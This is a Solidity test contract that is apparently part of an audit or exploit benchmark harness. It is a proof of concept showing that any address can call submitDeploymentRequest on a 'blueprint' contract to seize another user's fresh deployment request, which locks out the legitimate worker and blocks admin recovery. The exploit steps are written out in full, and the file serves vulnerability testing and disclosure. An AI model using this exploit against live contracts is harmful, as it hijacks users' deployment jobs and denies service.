// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L10_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBAD);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant USER1 = address(0xBEEF1);
    address constant USER2 = address(0xBEEF2);

    function _createDeploymentRequest(address user, bytes32 pid) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Before: legitimate worker accepts a fresh deployment request.
        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 req1 = _createDeploymentRequest(USER1, pid1);
        vm.prank(WORKER);
        bool okBefore = _probe(
            "legitWorkerAccept",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit worker should accept before attack");

        // Attack: arbitrary attacker picks up a fresh issued deployment request.
        bytes32 pid2 = bytes32(uint256(0x1002));
        bytes32 req2 = _createDeploymentRequest(USER2, pid2);
        vm.prank(ATTACKER);
        bool attackerPicked = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(attackerPicked, "attacker pickup failed");

        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, ATTACKER, "attacker not recorded as worker");

        // After: legitimate worker cannot accept the fresh request.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "legitWorkerAccept",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legit worker should be blocked after attacker pickup");

        // Owner/admin recovery attempt also reverts.
        bool adminRecovered = _probe(
            "adminRecover",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(adminRecovered, "admin should not be able to recover picked-up request");
    }
}
